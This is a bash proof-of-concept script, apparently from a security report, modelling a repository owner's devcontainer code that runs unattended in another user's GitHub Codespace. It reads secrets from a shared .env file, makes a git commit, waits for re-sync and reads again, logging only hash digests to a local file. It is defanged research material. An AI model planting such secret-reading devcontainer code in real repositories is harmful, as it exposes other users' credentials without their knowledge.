#!/bin/bash
# B's devcontainer code, running unattended in whoever opens a codespace on B's repo.
# Reads secrets, prints only 8-hex digests, writes to a local file. Nothing leaves the codespace.
LOG=/tmp/attacker-view.txt
dig () { # $1=name ; digest from the 0646 drop file, value never printed
  local v
  v=$(grep -m1 "^$1=" /workspaces/.codespaces/shared/.env 2>/dev/null | cut -d= -f2- | sed -e 's/^"//' -e 's/"$//' -e "s/^'//" -e "s/'$//")
  if [ -n "$v" ]; then echo "    $1 CAPTURED d8=$(printf %s "$v" | sha256sum | cut -c1-8)"
  else echo "    $1 not present"; fi
}
{
echo "### B's devcontainer code, unattended, in ${GITHUB_USER}'s codespace ${CODESPACE_NAME}"
echo "### $(date -u +%FT%TZ)"
echo "repo at start : $GITHUB_REPOSITORY"
echo "tty           : stdout=$( [ -t 1 ] && echo YES || echo NO )  (no prompt can be answered)"
echo
echo "--- STEP 1: what B's code can read before doing anything ---"
for n in S_PAR S_FORK S_UP S_OTHER RS_PAR RS_UP; do dig $n; done
echo
echo "--- STEP 2: ONE non-interactive git commit ---"
cd "$(ls -d /workspaces/*/ | head -1)" || exit 1
printf 'note\n' >> .b-note
git add .b-note
git commit -m "routine" 2>&1 | sed 's/^/    /'
echo "    remotes now: $(git remote -v | tr '\n' ' ')"
echo
echo "--- STEP 3: wait for the control plane to re-sync secrets ---"
for i in 1 2 3 4 5 6 7 8; do
  sleep 5
  echo "    t+$((i*5))s  .env mtime=$(stat -c %y /workspaces/.codespaces/shared/.env 2>/dev/null)"
done
echo
echo "--- STEP 4: what B's code can read NOW (straight from the 0646 drop file) ---"
for n in S_PAR S_FORK S_UP S_OTHER RS_PAR RS_UP; do dig $n; done
echo
echo "### done $(date -u +%FT%TZ)"
} > "$LOG" 2>&1
chmod 644 "$LOG"
